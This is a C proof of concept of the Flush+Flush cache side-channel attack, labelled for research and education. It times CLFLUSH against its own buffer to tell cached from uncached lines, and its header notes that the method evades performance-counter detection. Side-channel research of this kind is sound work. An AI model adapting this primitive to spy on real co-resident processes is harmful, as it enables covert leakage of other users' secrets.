/*
 * Flush+Flush proof-of-concept
 *
 * A stealthier variant of Flush+Reload: instead of timing a reload,
 * times the CLFLUSH instruction itself.
 *   - Fast CLFLUSH: line was NOT in cache (victim didn't access it)
 *   - Slow CLFLUSH: line WAS in cache (victim accessed it)
 *
 * This leaves NO cache miss signature in HPCs — only IPC drops.
 * For research/educational use only.
 * Compile: gcc -O0 -msse2 -o flush_flush flush_flush.c
 */

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <x86intrin.h>

#define CACHE_LINE_SIZE 64
#define DEFAULT_THRESHOLD 170  /* clflush cycles: in-cache vs not-in-cache */
#define DEFAULT_ITERATIONS 1000000

static inline uint64_t rdtsc_begin(void) {
    uint32_t lo, hi;
    __asm__ __volatile__("mfence\nlfence\nrdtsc\nlfence"
                         : "=a"(lo), "=d"(hi));
    return ((uint64_t)hi << 32) | lo;
}

static inline uint64_t rdtsc_end(void) {
    uint32_t lo, hi;
    __asm__ __volatile__("rdtscp\nlfence" : "=a"(lo), "=d"(hi) :: "ecx");
    return ((uint64_t)hi << 32) | lo;
}

/* Time how long CLFLUSH takes on addr */
static inline uint64_t time_clflush(const void *addr) {
    uint64_t t0 = rdtsc_begin();
    _mm_clflush(addr);
    _mm_mfence();
    uint64_t t1 = rdtsc_end();
    return t1 - t0;
}

int main(int argc, char *argv[]) {
    uint64_t threshold = DEFAULT_THRESHOLD;
    int iterations = DEFAULT_ITERATIONS;

    if (argc > 1) threshold = (uint64_t)atoi(argv[1]);
    if (argc > 2) iterations = atoi(argv[2]);

    char *shared_buf = (char *)aligned_alloc(CACHE_LINE_SIZE, 4096);
    if (!shared_buf) { perror("aligned_alloc"); return 1; }
    memset(shared_buf, 0xCD, 4096);
    char *target = shared_buf + CACHE_LINE_SIZE;

    uint64_t in_cache = 0, not_in_cache = 0;
    fprintf(stderr, "[flush_flush] threshold=%lu iterations=%d\n", threshold, iterations);

    for (int i = 0; i < iterations; i++) {
        /* First flush: bring to known state */
        _mm_clflush(target);
        _mm_mfence();

        /* Victim would access here */
        struct timespec ts = {0, 1};
        nanosleep(&ts, NULL);

        /* Second flush: time it */
        uint64_t cycles = time_clflush(target);

        if (cycles >= threshold) {
            in_cache++;
            printf("IN_CACHE  cycles=%-5lu i=%d\n", cycles, i);
        } else {
            not_in_cache++;
        }

        if (i % 100000 == 0 && i > 0) {
            fprintf(stderr, "  [%d] in_cache=%lu not_in_cache=%lu\n",
                    i, in_cache, not_in_cache);
        }
    }

    fprintf(stderr, "RESULT: in_cache=%lu not_in_cache=%lu detection_rate=%.2f%%\n",
            in_cache, not_in_cache, 100.0 * in_cache / iterations);
    free(shared_buf);
    return 0;
}
